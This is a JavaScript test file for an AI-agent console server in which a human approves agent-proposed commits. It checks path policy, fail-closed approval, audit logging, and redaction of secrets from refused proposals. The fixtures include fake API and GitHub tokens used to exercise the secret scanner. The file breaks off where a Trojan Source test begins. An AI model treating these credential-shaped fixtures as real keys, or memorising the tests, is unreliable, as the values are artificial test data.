// W3-IF: the console server fixes from Vera (P2), Iris (P5) and Rafa (P6). One test (or more) per item; each fails if its fix is
// reverted (checked by mutation, see the Handoff of card W3-IF).
import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFile } from "node:fs/promises";
import path from "node:path";
import Anthropic from "@anthropic-ai/sdk";
import { checkWritePath, AGENT_AREAS } from "../../netlify/lib/console/policy.mjs";
import { createProposalStore } from "../../netlify/lib/console/proposals.mjs";
import { takeApproveSlot } from "../../netlify/lib/console/counters.mjs";
import { staleCheck } from "../../netlify/lib/console/approval.mjs";
import { mapClaudeError } from "../../netlify/lib/console/claude.mjs";
import { TOOLS } from "../../netlify/lib/console/tools.mjs";
import { configHandler } from "../../netlify/lib/console/config-route.mjs";
import { withSweep } from "../../netlify/lib/console/deps.mjs";
import { saveState, loadState, sweepExpired, createJobLog, JOB_FINISHED_TTL_MS, STATE_TTL_MS } from "../../netlify/lib/console/jobs.mjs";
import { handleApprove, handleChat, handleRun, handleJob, CHAT_CLIENT, RUN_CLIENT } from "../../netlify/lib/console/handlers.mjs";
import { memoryStore, memoryStores, noEtagStore, githubStub, makeDeps, req, readNdjson, fakeClaude, until, ADMIN, ROOT } from "./helpers.mjs";

const ALL = Object.keys(AGENT_AREAS);
const writableBy = (p) => ALL.filter((a) => checkWritePath(p, a).ok);
const blob = (t) => createHash("sha1").update(`blob ${Buffer.byteLength(t)}\0${t}`).digest("hex");
const captureErrors = async (fn) => {
  const lines = [];
  const orig = console.error;
  console.error = (...a) => lines.push(a.join(" "));
  try { return { result: await fn(), lines }; } finally { console.error = orig; }
};

// ---- policy: P2-1, P2-3, P2-5, P2-6 -------------------------------------------------------------------------------------
test("P2-1: nothing under tests/ is writable by any agent, in any letter case; qa-engineer has no console area", () => {
  for (const p of ["tests/x.test.mjs", "tests/mocks/x.mjs", "tests/local/run.mjs", "tests/functions/chat.test.mjs", "tests/e2e/home.spec.mjs",
    "tests/unit/a.test.mjs", "tests/README.md", "tests"]) {
    for (const v of [p, p.toUpperCase(), `Tests${p.slice(5)}`]) assert.deepEqual(writableBy(v), [], v);
  }
  assert.deepEqual(AGENT_AREAS["qa-engineer"], []);
});

test("P2-3: every page and page script on the sign-in path is never writable", () => {
  const paths = ["site/app/login/index.html", "site/app/signup/index.html", "site/app/forgot/index.html", "site/app/login/login.css",
    "site/app/js/pages/login.mjs", "site/app/js/pages/signup.mjs", "site/app/js/pages/forgot.mjs", "site/app/js/pages/reset.mjs",
    "site/app/js/pages/callback.mjs", "site/app/js/pages/login.js", "site/app/js/pages/signup.html"];
  for (const p of paths) {
    assert.deepEqual(writableBy(p), [], p);
    assert.deepEqual(writableBy(p.replace(/[a-z]+(\.[a-z]+)$/, (m) => m.toUpperCase())), [], `${p} with an uppercase file name`);
  }
  // The other page scripts stay with mobile-pwa-expert.
  assert.deepEqual(writableBy("site/app/js/pages/home.mjs"), ["mobile-pwa-expert"]);
  assert.deepEqual(writableBy("site/app/js/pages/login-help.mjs"), ["mobile-pwa-expert"]); // a different stem
});

test("P2-5: an uppercase letter in any folder segment is refused (T-PATH-2 SITE/APP/x.js); file names may keep case", () => {
  for (const p of ["SITE/APP/x.js", "site/APP/js/x.js", "Site/app/js/views/a.js", "site/app/JS/views/a.js", "Docs/plan.md", "docs/Design/flows/a.md"]) {
    assert.deepEqual(writableBy(p), [], p);
    for (const a of ALL) {
      const r = checkWritePath(p, a);
      assert.equal(r.ok, false);
    }
  }
  assert.match(checkWritePath("SITE/APP/x.js", "mobile-pwa-expert").reason, /lowercase/);
  assert.deepEqual(writableBy("docs/README.md"), ["orchestrator"]);
  assert.deepEqual(writableBy("site/app/js/views/HomeView.mjs"), ["mobile-pwa-expert"]);
});

test("P2-6: docs/agent-brains.md and docs/hearthlist-product-document.md are never writable", () => {
  for (const p of ["docs/agent-brains.md", "docs/hearthlist-product-document.md", "docs/Agent-Brains.md", "docs/HEARTHLIST-PRODUCT-DOCUMENT.md"]) assert.deepEqual(writableBy(p), [], p);
  assert.deepEqual(writableBy("docs/agent-changelog.md"), ["orchestrator"]); // the rest of docs/ is unchanged
});

// ---- P2-2: compare-and-set fails closed without an etag -------------------------------------------------------------------
test("P2-2: the memory store mirrors @netlify/blobs: a falsy onlyIfMatch is dropped (so the console must never send one)", async () => {
  const s = memoryStore();
  await s.set("k", "1");
  assert.equal((await s.set("k", "2", { onlyIfMatch: "" })).modified, true, "Blobs 11.1.12 writes unconditionally");
});

test("P2-2: transition() writes nothing when the etag is missing or empty, or when the record or the write has no etag", async () => {
  const base = memoryStore();
  const ps = createProposalStore(base);
  const p = await ps.create({ agent: "orchestrator", title: "t", summary: "", baseSha: "b", files: [{ path: "docs/a.md", action: "create", content: "x" }] });
  const n = base.writes.length;
  for (const etag of [undefined, null, "", 0]) assert.equal(await ps.transition({ id: p.id, etag, from: ["pending"], to: "approving" }), null, String(etag));
  assert.equal(base.writes.length, n, "no write attempted");
  // A store that reports no etags: the read has none, so no write.
  const bare = createProposalStore(noEtagStore(base));
  assert.equal(await bare.transition({ id: p.id, etag: "", from: ["pending"], to: "approving" }), null);
  assert.equal(base.writes.length, n);
  assert.equal((await ps.status(p.id)).data.status, "pending");
});

test("P2-2: with an etag-less proposals store, two parallel Approves commit nothing (fail closed) and GitHub is never written", async () => {
  const gh = githubStub({ files: { "docs/plan.md": "old\n" } });
  const stores = { ...memoryStores(), proposals: noEtagStore() };
  const deps = makeDeps({ stores, gh });
  const ps = createProposalStore(stores.proposals, { now: deps.now });
  const p = await ps.create({ agent: "orchestrator", title: "t", summary: "", baseSha: gh.head, files: [{ path: "docs/plan.md", action: "update", beforeSha: blob("old\n"), before: "old\n", content: "new\n" }] });
  const go = () => handleApprove(req(`/api/console/proposals/${p.id}/approve`, { method: "POST", body: { sha256: p.sha256 } }), { user: ADMIN }, deps);
  const [a, b] = await Promise.all([go(), go()]);
  assert.deepEqual([a.status, b.status], [409, 409]);
  assert.equal(gh.calls.filter((c) => c.method !== "GET").length, 0);
  assert.equal((await ps.status(p.id)).data.status, "pending");
});

test("P2-2: takeApproveSlot refuses when the counter record or the write has no etag, and never sends an empty onlyIfMatch", async () => {
  const at = () => new Date("2026-12-08T10:00:00Z");
  const s = noEtagStore();
  assert.equal((await takeApproveSlot(s, ADMIN.id, at)).ok, false, "the first write came back without an etag");
  const n = s.writes.length;
  assert.equal((await takeApproveSlot(s, ADMIN.id, at)).ok, false, "a record without an etag can't be compare-and-set");
  assert.equal(s.writes.length, n, "no unconditional write");
  assert.ok(!s.writes.some((w) => "onlyIfMatch" in w.opts && !w.opts.onlyIfMatch));
  // The normal store still counts.
  assert.deepEqual(await takeApproveSlot(memoryStore(), ADMIN.id, at), { ok: true, count: 1 });
});

// ---- P2-7: audit before the commit ----------------------------------------------------------------------------------------
async function approveSetup(storesOverride = {}) {
  const gh = githubStub({ files: { "docs/plan.md": "old\n" } });
  const stores = { ...memoryStores(), ...storesOverride };
  const deps = makeDeps({ stores, gh });
  const ps = createProposalStore(stores.proposals, { now: deps.now });
  const p = await ps.create({ agent: "orchestrator", title: "t", summary: "", baseSha: gh.head, files: [{ path: "docs/plan.md", action: "update", beforeSha: blob("old\n"), before: "old\n", content: "new\n" }] });
  const approve = () => handleApprove(req(`/api/console/proposals/${p.id}/approve`, { method: "POST", body: { sha256: p.sha256 } }), { user: ADMIN }, deps);
  return { gh, stores, deps, ps, p, approve };
}

test("P2-7: a failed audit write stops Approve before any GitHub call: 503 audit_unavailable, proposal still pending", async () => {
  const broken = memoryStore();
  broken.set = async () => { throw new Error("blobs down"); };
  const { gh, ps, p, approve } = await approveSetup({ audit: broken });
  const { result: r, lines } = await captureErrors(approve);
  assert.equal(r.status, 503);
  assert.deepEqual(await r.json(), { error: "audit_unavailable" });
  assert.equal(r.headers.get("retry-after"), "30");
  assert.equal(gh.calls.length, 0, "no GitHub call at all");
  assert.equal((await ps.status(p.id)).data.status, "pending");
  assert.ok(lines.some((l) => /audit write failed/.test(l)));
});

test("P2-7: on success the audit log holds approve_started before approved, with the same hash", async () => {
  const { stores, p, approve } = await approveSetup();
  assert.equal((await approve()).status, 200);
  const entries = [...stores.audit.data.values()].map((e) => JSON.parse(e.value));
  assert.deepEqual(entries.map((e) => e.action === "approve" ? e.result : e.action), ["approve_started", "approved"]);
  assert.ok(entries.every((e) => e.sha256 === p.sha256 && e.userId === ADMIN.id));
});

// ---- P2-8: expiry and the sweep -----------------------------------------------------------------------------------------
test("P2-8: an expired resume state is deleted when read; a live one is kept; another user's is left alone", async () => {
  const s = memoryStore();
  const t0 = Date.parse("2026-12-08T10:00:00Z");
  await saveState(s, "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", { owner: ADMIN.id, messages: [] }, () => new Date(t0));
  assert.ok(await loadState(s, "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", ADMIN.id, t0 + 1000));
  assert.equal(await loadState(s, "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", "someone-else", t0 + STATE_TTL_MS + 1), null);
  assert.ok(s.data.has("aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa/state"), "not deleted on another user's read");
  assert.equal(await loadState(s, "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", ADMIN.id, t0 + STATE_TTL_MS + 1), null);
  assert.equal(s.data.has("aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa/state"), false);
});

test("P2-8: the sweep deletes at most 20 expired keys per call, oldest first, and never touches live data", async () => {
  const s = memoryStore();
  const t0 = Date.parse("2026-12-08T10:00:00Z");
  const id = (n) => `${String(n).padStart(8, "0")}-0000-4000-8000-000000000000`;
  for (let n = 0; n < 15; n++) await saveState(s, id(n), { owner: ADMIN.id, messages: [] }, () => new Date(t0 + n));
  await saveState(s, id(99), { owner: ADMIN.id, messages: [] }, () => new Date(t0 + STATE_TTL_MS)); // still live at the sweep time
  const sweepAt = t0 + STATE_TTL_MS + 100;
  assert.equal(await sweepExpired(s, sweepAt), 20, "10 states + their 10 index entries");
  assert.equal([...s.data.keys()].filter((k) => k.endsWith("/state")).length, 6);
  assert.ok(!s.data.has(`${id(0)}/state`) && s.data.has(`${id(14)}/state`), "oldest expiry first");
  assert.equal(await sweepExpired(s, sweepAt), 10);
  assert.deepEqual([...s.data.keys()].filter((k) => k.endsWith("/state")), [`${id(99)}/state`]);
  assert.equal(await sweepExpired(s, sweepAt), 0);
});

test("P2-8: a finished job is kept 1 h for re-reads, then the sweep removes all of its keys (more than 20: over two requests)", async () => {
  const s = memoryStore();
  const t0 = Date.parse("2026-12-08T10:00:00Z");
  const jobId = "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb";
  const log = createJobLog(s, jobId, { now: () => new Date(t0) });
  await log.append("start", { owner: ADMIN.id });
  for (let i = 0; i < 23; i++) await log.append("text", { text: "x" });
  await log.append("done", {});
  const eventKeys = () => [...s.data.keys()].filter((k) => k.startsWith(`${jobId}/`));
  assert.equal(await sweepExpired(s, t0 + JOB_FINISHED_TTL_MS - 1), 0, "not yet");
  assert.equal(eventKeys().length, 25);
  assert.equal(await sweepExpired(s, t0 + JOB_FINISHED_TTL_MS), 20);
  assert.equal(eventKeys().length, 5);
  assert.ok(eventKeys().includes(`${jobId}/0000`), "start (the owner) goes last");
  await sweepExpired(s, t0 + JOB_FINISHED_TTL_MS);
  assert.equal(eventKeys().length, 0);
});

test("P2-8: GET jobs answers 410 gone for an expired job (and deletes it) and for a job the page saw that no longer exists", async () => {
  const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: {} }) });
  const jobId = "cccccccc-cccc-4ccc-8ccc-cccccccccccc";
  const log = createJobLog(deps.stores.jobs, jobId, { now: deps.now });
  await log.append("start", { owner: ADMIN.id, agent: "orchestrator" });
  await log.append("done", {});
  const poll = (after = -1) => handleJob(req(`/api/console/jobs/${jobId}?after=${after}`), { user: ADMIN }, deps);
  assert.equal((await poll()).status, 200);
  deps.advance(JOB_FINISHED_TTL_MS);
  const r = await poll(1);
  assert.equal(r.status, 410);
  assert.deepEqual(await r.json(), { error: "gone" });
  assert.equal([...deps.stores.jobs.data.keys()].filter((k) => k.startsWith(`${jobId}/`)).length, 0);
  assert.equal((await poll(0)).status, 410, "seen before, gone now");
  assert.equal((await poll(-1)).status, 200, "never seen: still an empty list (the run may not have started yet)");
});

test("P2-8: a run with no event for 16 minutes is closed as interrupted on read, so the page stops polling", async () => {
  const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: {} }) });
  const jobId = "dddddddd-dddd-4ddd-8ddd-dddddddddddd";
  await createJobLog(deps.stores.jobs, jobId, { now: deps.now }).append("start", { owner: ADMIN.id, agent: "orchestrator" });
  const poll = async () => (await handleJob(req(`/api/console/jobs/${jobId}`), { user: ADMIN }, deps)).json();
  deps.advance(15 * 60_000);
  assert.equal((await poll()).finished, false);
  deps.advance(60_000);
  const b = await poll();
  assert.equal(b.finished, true);
  assert.deepEqual(b.events.at(-1).data, { code: "interrupted" });
});

test("P2-8: withSweep runs the sweep on every request before the handler; a failing sweep never fails the request", async () => {
  const deps = makeDeps({ stores: memoryStores() });
  const t = deps.nowMs();
  await saveState(deps.stores.jobs, "eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee", { owner: ADMIN.id, messages: [] }, () => new Date(t - STATE_TTL_MS - 1));
  let seenByHandler;
  const h = withSweep(async (r, c, d) => { seenByHandler = d.stores.jobs.data.has("eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee/state"); return new Response("ok"); });
  assert.equal(await (await h(req("/x"), { user: ADMIN }, deps)).text(), "ok");
  assert.equal(seenByHandler, false, "swept before the handler ran");
  deps.stores.jobs.list = async () => { throw new Error("blobs down"); };
  const { result, lines } = await captureErrors(() => h(req("/x"), { user: ADMIN }, deps));
  assert.equal(result.status, 200);
  assert.ok(lines.some((l) => /sweep failed/.test(l)));
});

// ---- P5-1: a duplicate POST of a live jobId -------------------------------------------------------------------------------
async function concurrentRun(advanceBeforeSecond) {
  const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: { "docs/plan.md": "x\n" } }) });
  let release;
  const gate = new Promise((r) => { release = r; });
  const fake = fakeClaude([{ text: "working", gate }]);
  deps.makeClaude = () => fake.client;
  const jobId = "12121212-1212-4121-8121-121212121212";
  const post = () => handleRun(req("/api/console/run", { method: "POST", body: { jobId, agent: "orchestrator", messages: [{ role: "user", content: "go" }] } }), { user: ADMIN }, deps);
  const first = post();
  await until(() => fake.calls.length === 1);
  deps.advance(advanceBeforeSecond);
  const second = await post();
  release();
  const firstRes = await first;
  const types = [...deps.stores.jobs.data.keys()].filter((k) => /\/\d{4}$/.test(k)).sort().map((k) => JSON.parse(deps.stores.jobs.data.get(k).value));
  return { second, firstRes, events: types, fake };
}

test("P5-1: two concurrent POSTs of one jobId while the first run is live: 409 for the second, no interrupted, the first finishes", async () => {
  const { second, firstRes, events, fake } = await concurrentRun(30_000);
  assert.equal(second.status, 409);
  assert.equal(firstRes.status, 202);
  assert.equal(fake.calls.length, 1, "the model ran once");
  assert.ok(!events.some((e) => e.type === "error"), JSON.stringify(events.map((e) => e.type)));
  assert.equal(events.at(-1).type, "done");
});

test("P5-1: the same duplicate after 2 minutes without an event closes the stale run as interrupted", async () => {
  const { second, events } = await concurrentRun(2 * 60_000);
  assert.equal(second.status, 409);
  const err = events.find((e) => e.type === "error");
  assert.deepEqual(err?.data, { code: "interrupted" });
});

test("P5-1: a long silent round writes a heartbeat at most once a minute, so a live run never looks stale", async () => {
  const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: {} }) });
  const fake = fakeClaude([{}], { onRound: (i, phase) => { if (phase === "start") deps.advance(61_000); } }); // thinking: events, no text
  deps.makeClaude = () => fake.client;
  const jobId = "13131313-1313-4131-8131-131313131313";
  await handleRun(req("/api/console/run", { method: "POST", body: { jobId, agent: "orchestrator", messages: [{ role: "user", content: "hi" }] } }), { user: ADMIN }, deps);
  const ev = await (await handleJob(req(`/api/console/jobs/${jobId}`), { user: ADMIN }, deps)).json();
  assert.ok(ev.events.some((e) => e.type === "progress" && e.data.step === "working"), JSON.stringify(ev.events.map((e) => e.type)));
});

// ---- P5-3: the config route uses the guard's key-shape rule --------------------------------------------------------------
test("P5-3: the config route accepts only PUBLISHABLE_KEY_RE keys (imported from netlify/lib/auth/index.mjs)", async () => {
  const run = (key) => configHandler(new Request("https://c.example/api/console/config"), { supabaseUrl: () => "https://abc.supabase.co", env: { SUPABASE_PUBLISHABLE_KEY: key } });
  assert.equal((await run("sb_publishable_abc_DEF-1")).status, 200);
  for (const bad of ["sb_publishable_", "sb_publishable_abc def", "sb_publishable_abc\n", "sb_publishable_a$b", "sb_secret_x", "eyJhbGciOi.x.y", "", undefined]) {
    const { result } = await captureErrors(() => run(bad));
    assert.equal(result.status, 500, JSON.stringify(bad));
  }
  const src = await readFile(path.join(ROOT, "netlify/lib/console/config-route.mjs"), "utf8");
  assert.match(src, /import \{ PUBLISHABLE_KEY_RE \} from "\.\.\/auth\/index\.mjs"/);
  assert.ok(!/startsWith\(/.test(src));
});

// ---- P6-1: strict schema shape ------------------------------------------------------------------------------------------
test("P6-1: no tool schema uses an array-valued type; propose_change content is anyOf string | null", () => {
  const walk = (node, at) => {
    if (!node || typeof node !== "object") return;
    if ("type" in node) assert.equal(typeof node.type, "string", `${at}.type`);
    for (const [k, v] of Object.entries(node)) walk(v, `${at}.${k}`);
  };
  for (const t of TOOLS) walk(t.input_schema, t.name);
  const content = TOOLS.find((t) => t.name === "propose_change").input_schema.properties.files.items.properties.content;
  assert.deepEqual(content.anyOf, [{ type: "string" }, { type: "null" }]);
});

// ---- P6-2: chat time budget ---------------------------------------------------------------------------------------------
function chatSetup() {
  const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: { "docs/plan.md": "the plan\n" } }) });
  const seenOpts = [];
  const use = (fake) => { deps.makeClaude = (settings, opts) => { seenOpts.push(opts); return fake.client; }; };
  const chat = () => handleChat(req("/api/console/chat", { method: "POST", body: { agent: "orchestrator", messages: [{ role: "user", content: "go" }] } }), { user: ADMIN }, deps);
  return { deps, use, chat, seenOpts };
}
const readRound = { tool_use: [{ name: "read_file", input: { path: "docs/plan.md" } }] };

test("P6-2: a new chat round starts only while elapsed < 20 s: at 21 s the next round is not started and the turn hands off", async () => {
  const { deps, use, chat } = chatSetup();
  const fake = fakeClaude([readRound, { text: "done" }], { onRound: (i, phase) => { if (phase === "final") deps.advance(21_000); } });
  use(fake);
  const ev = await readNdjson(await chat());
  assert.equal(fake.calls.length, 1, "the late round was not started");
  assert.equal(ev.at(-1).type, "handoff");
  assert.equal(ev.at(-1).aborted, undefined);
  const st = await deps.stores.jobs.get(`${ev.at(-1).resumeFrom}/state`, { type: "json" });
  assert.equal(st.messages.at(-1).role, "user", "the saved conversation ends with the tool results");
});

test("P6-2: control: at 19 s the next round still starts", async () => {
  const { deps, use, chat } = chatSetup();
  const fake = fakeClaude([readRound, { text: "done" }], { onRound: (i, phase) => { if (phase === "final" && i === 0) deps.advance(19_000); } });
  use(fake);
  const ev = await readNdjson(await chat());
  assert.equal(fake.calls.length, 2);
  assert.equal(ev.at(-1).type, "done");
});

test("P6-2: the chat client is timeout 25 s with no retries; the background run keeps 5 min and 2 retries", async () => {
  assert.deepEqual(CHAT_CLIENT, { timeout: 25_000, maxRetries: 0 });
  assert.deepEqual(RUN_CLIENT, { timeout: 300_000, maxRetries: 2 });
  const { deps, use, chat, seenOpts } = chatSetup();
  use(fakeClaude([{ text: "hi" }]));
  await readNdjson(await chat());
  assert.deepEqual(seenOpts, [{ timeout: 25_000, maxRetries: 0 }]);
  await handleRun(req("/api/console/run", { method: "POST", body: { jobId: "14141414-1414-4141-8141-141414141414", agent: "orchestrator", messages: [{ role: "user", content: "hi" }] } }), { user: ADMIN }, deps);
  assert.deepEqual(seenOpts[1], { timeout: 300_000, maxRetries: 2 });
});

test("P6-2: a round still streaming at the abort deadline is aborted through its AbortSignal and the turn hands off", async () => {
  const { deps, use, chat } = chatSetup();
  deps.chatAbortMs = 1500; // stands in for 55 s. Wall time: 40 ms could fire before round 2 started on a loaded machine (QA flake, 2 of 6 runs).
  const fake = fakeClaude([readRound, { text: "partial", hang: true }]);
  use(fake);
  const ev = await readNdjson(await chat());
  assert.equal(fake.calls.length, 2, "round 2 started before the deadline (else the test measured the machine, not the code)");
  assert.ok(fake.calls[1].opts.signal instanceof AbortSignal, "the stream got the signal");
  assert.equal(fake.calls[1].opts.signal.aborted, true);
  const last = ev.at(-1);
  assert.equal(last.type, "handoff");
  assert.equal(last.aborted, true);
  const st = await deps.stores.jobs.get(`${last.resumeFrom}/state`, { type: "json" });
  assert.equal(st.messages.length, 3, "prompt, round 1, tool results: the aborted round is dropped");
  assert.equal(st.messages.at(-1).role, "user");
});

test("P6-2: a chat request that times out (25 s, no retry) also hands off instead of failing", async () => {
  const { use, chat } = chatSetup();
  use(fakeClaude([{ error: new Anthropic.APIConnectionTimeoutError() }]));
  const ev = await readNdjson(await chat());
  assert.equal(ev.at(-1).type, "handoff");
});

// ---- P6-3, P6-4, P6-5: GitHub mapping and the stale check ----------------------------------------------------------------
const twentyFiles = () => Object.fromEntries(Array.from({ length: 20 }, (_, i) => [`docs/f${i}.md`, `v${i}\n`]));
async function twentySetup() {
  const files = twentyFiles();
  const gh = githubStub({ files });
  const deps = makeDeps({ stores: memoryStores(), gh });
  const ps = createProposalStore(deps.stores.proposals, { now: deps.now });
  const p = await ps.create({ agent: "orchestrator", title: "t", summary: "", baseSha: gh.head,
    files: Object.entries(files).map(([path, t]) => ({ path, action: "update", beforeSha: blob(t), before: t, content: `${t}more\n` })) });
  gh.push({ "docs/unrelated.md": "moved main\n" });
  const approve = () => handleApprove(req(`/api/console/proposals/${p.id}/approve`, { method: "POST", body: { sha256: p.sha256 } }), { user: ADMIN }, deps);
  return { gh, deps, ps, p, approve };
}
const slowContents = (deps, gh, ms, track) => {
  const real = gh.fetchImpl;
  deps.fetchImpl = async (url, init) => {
    if (!new URL(url).pathname.includes("/contents/")) return real(url, init);
    track.now += 1; track.max = Math.max(track.max, track.now);
    try { await new Promise((r) => setTimeout(r, ms)); return await real(url, init); } finally { track.now -= 1; }
  };
};

test("P6-4: when main moved, the 20 touched files are re-read 10 at a time, then the commit goes ahead", async () => {
  const { gh, deps, approve } = await twentySetup();
  const track = { now: 0, max: 0 };
  slowContents(deps, gh, 15, track);
  const r = await approve();
  assert.equal(r.status, 200);
  assert.equal(track.max, 10, "at most 10 in parallel, and actually parallel");
  assert.equal(gh.calls.filter((c) => c.path.startsWith("/contents/")).length, 20);
});

test("P6-4: the stale check has an overall deadline: hitting it answers 409 stale with no write to GitHub", async () => {
  const { gh, deps, ps, p, approve } = await twentySetup();
  slowContents(deps, gh, 200, { now: 0, max: 0 });
  deps.staleCheckMs = 30;
  const r = await approve();
  assert.equal(r.status, 409);
  assert.deepEqual(await r.json(), { error: "stale" });
  assert.equal(gh.calls.filter((c) => c.method !== "GET").length, 0);
  assert.equal((await ps.status(p.id)).data.status, "stale");
  assert.equal(await staleCheck({ contents: () => new Promise(() => {}) }, [{ path: "a" }], "h", { deadlineMs: 5 }), "deadline");
});

test("P6-5: only a 422 'not a fast forward' on the ref update is stale; another 422 there is github_error and failed", async () => {
  const run = async (message) => {
    const { gh, ps, p, approve } = await approveSetup();
    gh.failOn = (m, path) => (m === "PATCH" ? new Response(JSON.stringify({ message }), { status: 422 }) : null);
    const r = await approve();
    return { status: r.status, body: await r.json(), state: (await ps.status(p.id)).data.status };
  };
  assert.deepEqual(await run("Update is not a fast forward"), { status: 409, body: { error: "stale" }, state: "stale" });
  assert.deepEqual(await run("Reference update failed"), { status: 502, body: { error: "github_error" }, state: "failed" });
  assert.deepEqual(await run("Object does not exist"), { status: 502, body: { error: "github_error" }, state: "failed" });
});

// ---- P6-6: Claude error type logged, never the message -------------------------------------------------------------------
test("P6-6: 400, 429 and 5xx log the API error type (never the message); invalid_request_error maps to config", async () => {
  const mk = (status, type) => Object.assign(new Error("SECRET-PROVIDER-MESSAGE"), { status, error: { type: "error", error: { type, message: "SECRET-PROVIDER-MESSAGE" } }, headers: new Headers() });
  const cases = [[400, "invalid_request_error", { code: "config" }], [400, "something_else", { code: "server_error" }], [429, "rate_limit_error", { code: "spend_limit" }],
    [500, "api_error", { code: "server_error" }], [529, "overloaded_error", { code: "busy", retryAfter: 10 }], [504, "timeout_error", { code: "server_error" }]];
  for (const [status, type, expected] of cases) {
    const { result, lines } = await captureErrors(() => mapClaudeError(mk(status, type)));
    assert.deepEqual(result, expected, `${status} ${type}`);
    assert.ok(lines.some((l) => l.includes(`type=${type}`)), `${status}: ${lines}`);
    assert.ok(!lines.join("\n").includes("SECRET-PROVIDER-MESSAGE"), "message never logged");
  }
  // A type that isn't a short [a-z_] token is not echoed.
  const { lines } = await captureErrors(() => mapClaudeError(mk(400, "x\ny SECRET")));
  assert.ok(lines.some((l) => l.includes("type=unknown")));
});

// ---- refused proposals never echo their content back to the model (Quinn's client run) -----------------------------------
test("a refused propose_change has its file contents replaced in the history: the next request and the saved state hold no secret", async () => {
  const { startAnthropicMock } = await import("../mocks/anthropic.mjs");
  const { REFUSED_CONTENT_MARKER } = await import("../../netlify/lib/console/tools.mjs");
  const claude = await startAnthropicMock({ port: 0 });
  try {
    const SECRET = "sk-" + "ant-api03-REFUSED-SECRET-VALUE";
    const plain = [{ path: "docs/a.md", action: "create", content: "harmless\n" }];
    for (const [label, files, extra, reason] of [
      ["content check", [{ path: "docs/a.md", action: "create", content: `key ${SECRET}` }], {}, /secret/],
      ["path refused first (content never scanned)", [{ path: "netlify.toml", action: "update", content: `x ${SECRET}` }, { path: "docs/b.md", action: "delete", content: null }], {}, /never writable/],
      ["secret in the title", plain, { title: `Add ${SECRET}` }, /title looks like it contains a secret/],
      ["secret in the summary", plain, { summary: `Uses ${SECRET} for auth` }, /summary looks like it contains a secret/],
    ]) {
      claude.reset();
      const input = { title: "t", summary: "s", files, ...extra };
      claude.setRules([
        { match: { toolResult: false }, respond: { tool_use: [{ name: "propose_change", input }], stop_reason: "tool_use" }, times: 1 },
        { match: { toolResult: true }, respond: { tool_use: [{ name: "read_file", input: { path: "docs/plan.md" } }], stop_reason: "tool_use" }, times: 1 },
      ]);
      const deps = makeDeps({ stores: memoryStores(), gh: githubStub({ files: { "docs/plan.md": "p\n" } }), anthropicUrl: claude.url });
      const realNow = deps.nowMs;
      deps.nowMs = () => realNow() + (claude.requests().length >= 2 ? 21_000 : 0); // past the 20 s budget after round 2: hand off
      const ev = await readNdjson(await handleChat(req("/api/console/chat", { method: "POST", body: { agent: "orchestrator", messages: [{ role: "user", content: "go" }] } }), { user: ADMIN }, deps));
      const refused = ev.find((e) => e.type === "refused");
      assert.match(refused?.reason ?? "", reason, label);
      assert.ok(!JSON.stringify(ev).includes("REFUSED-SECRET-VALUE"), `${label}: nothing on the page stream either`);
      assert.equal(deps.stores.proposals.data.size, 0, `${label}: nothing stored`);
      const second = claude.requests()[1];
      assert.ok(second, label);
      const sent = JSON.stringify(second.messages);
      assert.ok(!sent.includes("REFUSED-SECRET-VALUE"), `${label}: the second request carries no secret`);
      assert.ok(sent.includes(REFUSED_CONTENT_MARKER), label);
      // Pairing stays valid: the tool_use keeps its id and shape, and the tool_result answers that id.
      const tu = second.messages[1].content.find((b) => b.type === "tool_use");
      const tr = second.messages[2].content.find((b) => b.type === "tool_result");
      assert.equal(tr.tool_use_id, tu.id);
      assert.deepEqual(tu.input.files.map((f) => [f.path, f.action, f.content]), files.map((f) => [f.path, f.action, f.content === null ? null : REFUSED_CONTENT_MARKER]));
      assert.deepEqual([tu.input.title, tu.input.summary], [REFUSED_CONTENT_MARKER, REFUSED_CONTENT_MARKER], `${label}: title and summary redacted on any refusal`);
      const hand = ev.at(-1);
      assert.equal(hand.type, "handoff", label);
      const state = deps.stores.jobs.data.get(`${hand.resumeFrom}/state`).value;
      assert.ok(!state.includes("REFUSED-SECRET-VALUE"), `${label}: the resume state carries no secret`);
    }
  } finally { claude.close(); }
});

test("title and summary secret scan is enforced twice: a stored proposal with a secret summary or title is 422 policy_denied at Approve, no GitHub call", async () => {
  const { proposalTextReason } = await import("../../netlify/lib/console/policy.mjs");
  const SECRET = "gh" + "p_abcdefSECRET";
  assert.equal(proposalTextReason({ title: "Fine", summary: "Fine" }), null);
  assert.match(proposalTextReason({ title: `x ${SECRET}`, summary: "" }), /title/);
  assert.match(proposalTextReason({ title: "x", summary: `y ${SECRET}` }), /summary/);
  assert.ok(!proposalTextReason({ title: "x", summary: `y ${SECRET}` }).includes(SECRET), "the reason never echoes the secret");
  for (const field of ["title", "summary"]) {
    const gh = githubStub({ files: { "docs/plan.md": "old\n" } });
    const deps = makeDeps({ stores: memoryStores(), gh });
    const ps = createProposalStore(deps.stores.proposals, { now: deps.now });
    const p = await ps.create({ agent: "orchestrator", title: "t", summary: "s", [field]: `has ${SECRET}`, baseSha: gh.head,
      files: [{ path: "docs/plan.md", action: "update", beforeSha: blob("old\n"), before: "old\n", content: "new\n" }] });
    const r = await handleApprove(req(`/api/console/proposals/${p.id}/approve`, { method: "POST", body: { sha256: p.sha256 } }), { user: ADMIN }, deps);
    assert.equal(r.status, 422, field);
    const body = await r.json();
    assert.equal(body.error, "policy_denied");
    assert.ok(!JSON.stringify(body).includes(SECRET));
    assert.equal(gh.calls.length, 0, field);
    assert.equal((await ps.status(p.id)).data.status, "failed");
  }
});

// ---- P2-14: bidi controls and invisible characters (Trojan Source) --------------------------------------------------------
const HIDDEN = {
